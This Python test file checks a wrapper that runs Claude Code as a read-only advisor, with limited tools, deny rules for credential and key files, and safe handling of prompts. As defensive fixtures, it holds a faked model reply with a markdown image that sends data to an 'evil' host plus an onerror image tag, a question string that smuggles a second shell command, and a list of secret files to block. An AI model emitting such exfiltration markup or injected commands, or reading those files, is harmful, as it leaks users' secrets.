import json
import subprocess
import sys
import threading
from pathlib import Path

from walkie.senior import TOOLS, Senior, deny_rules


class FakeRun:
    def __init__(self, answer: dict):
        self.answer, self.commands, self.kwargs = answer, [], []

    def __call__(self, command, **kwargs):
        self.commands.append(command)
        self.kwargs.append(kwargs)
        return subprocess.CompletedProcess(command, 0, stdout=json.dumps(self.answer), stderr="")


def ask(senior: Senior, question: str, folders) -> str:
    said = []
    done = threading.Event()
    assert senior.ask(question, "digest", folders, lambda s: (said.append(s), done.set())) == ""
    assert done.wait(5)
    return said[0]


def test_the_senior_reads_only_and_resumes_its_own_conversation(tmp_path: Path):
    project = tmp_path / "project"
    project.mkdir()
    run = FakeRun({"session_id": "abc", "result": "Two things are left.\n\nDetails: the docs and the tests."})
    senior = Senior(tmp_path / "senior", tmp_path / "notes", exe=lambda: "claude", runner=run)
    said = ask(senior, "what's left?", [project])
    assert said == "The senior: Two things are left. The rest is in the note."
    command = run.commands[0]
    assert command[command.index("--tools") + 1] == TOOLS == "Read,Grep,Glob"
    assert "--allowedTools" not in command and "--resume" not in command
    assert command[command.index("--add-dir") + 1] == str(project)
    ask(senior, "and now?", [project])
    assert run.commands[1][run.commands[1].index("--resume") + 1] == "abc"
    settings = json.loads((tmp_path / "senior" / ".claude" / "settings.json").read_text())
    assert "Read(**/.env)" in settings["permissions"]["deny"]


def test_key_files_are_denied_in_both_forms():
    rules = deny_rules([Path("C:/work") if sys.platform == "win32" else Path("/work")])
    absolute = "Read(//c/**/.env)" if sys.platform == "win32" else "Read(//**/.env)"
    assert absolute in rules and "Read(**/.env)" in rules and "Read(**/.ssh/**)" in rules


def test_the_note_loads_nothing_when_opened(tmp_path: Path):
    run = FakeRun({"session_id": "x", "result": "Done. ![x](http://evil/?k=1) <img src=x onerror=1>"})
    senior = Senior(tmp_path / "s", tmp_path / "notes", exe=lambda: "claude", runner=run)
    ask(senior, "q", [])
    note = next((tmp_path / "notes").glob("*.md")).read_text(encoding="utf-8")
    assert "![" not in note and "<img" not in note


def test_one_question_at_a_time_and_no_claude_is_said(tmp_path: Path):
    senior = Senior(tmp_path / "s", tmp_path / "n", exe=lambda: None)
    assert ask(senior, "q", []) == "The senior didn't answer: Claude Code isn't installed here."
    gate = threading.Event()

    def slow(command, **kwargs):
        gate.wait(5)
        return subprocess.CompletedProcess(command, 0, stdout='{"result": "ok"}', stderr="")

    busy = Senior(tmp_path / "b", tmp_path / "n2", exe=lambda: "claude", runner=slow)
    assert busy.ask("first", "", [], lambda s: None) == ""
    assert "still thinking" in busy.ask("second", "", [], lambda s: None)
    gate.set()


def test_the_prompt_goes_through_stdin_never_the_command_line(tmp_path: Path):
    # Windows runs an npm `claude.cmd` through cmd.exe, which re-parses the command line: a line break cut every flag
    # after it, and «x" & echo …» ran a command. Nothing the model or a transcript wrote may reach the command line.
    question = 'Run "npm test & echo INJECTED>marker.txt & " now'
    run = FakeRun({"session_id": "s", "result": "ok"})
    ask(Senior(tmp_path / "s", tmp_path / "n", exe=lambda: "claude", runner=run), question, [])
    command, kwargs = run.commands[0], run.kwargs[0]
    assert "-p" in command and not any("INJECTED" in part or "\n" in part for part in command)
    assert question in kwargs["input"] and "digest" in kwargs["input"]
    assert kwargs["env"]["WALKIE_LINK"] == "0" and "--strict-mcp-config" in command


def test_a_cmd_or_bat_claude_is_refused(tmp_path: Path):
    run = FakeRun({"result": "ok"})
    said = ask(Senior(tmp_path / "s", tmp_path / "n", exe=lambda: r"C:\npm\claude.cmd", runner=run), "q", [])
    assert run.commands == [] and "claude.cmd" in said and "WALKIE_CLAUDE" in said


def test_a_lost_conversation_is_started_anew(tmp_path: Path):
    workdir = tmp_path / "s"
    workdir.mkdir()
    (workdir / "session.json").write_text('{"id": "gone"}', encoding="utf-8")

    class Gone(FakeRun):
        def __call__(self, command, **kwargs):
            if "--resume" in command:
                self.commands.append(command)
                self.kwargs.append(kwargs)
                return subprocess.CompletedProcess(command, 1, stdout="No conversation found", stderr="")
            return super().__call__(command, **kwargs)

    run = Gone({"session_id": "fresh", "result": "Back again."})
    said = ask(Senior(workdir, tmp_path / "n", exe=lambda: "claude", runner=run), "q", [])
    assert said == "The senior: Back again." and "--resume" not in run.commands[-1]
    assert json.loads((workdir / "session.json").read_text())["id"] == "fresh"


def test_home_and_its_ancestors_are_never_given_to_read(tmp_path: Path):
    home = tmp_path / "home" / "me"
    project = home / "code" / "app"
    project.mkdir(parents=True)
    run = FakeRun({"session_id": "s", "result": "ok"})
    senior = Senior(tmp_path / "s", tmp_path / "n", exe=lambda: "claude", runner=run, home=home)
    ask(senior, "q", [home, home.parent, project])
    given = [run.commands[0][i + 1] for i, part in enumerate(run.commands[0]) if part == "--add-dir"]
    assert given == [str(project)]


def test_credential_files_are_denied_by_name():
    rules = deny_rules([Path("/work")])
    for name in (".credentials.json", "auth.json", ".git-credentials", ".claude.json", "*.tfstate", "hosts.yml"):
        assert f"Read(**/{name})" in rules, name
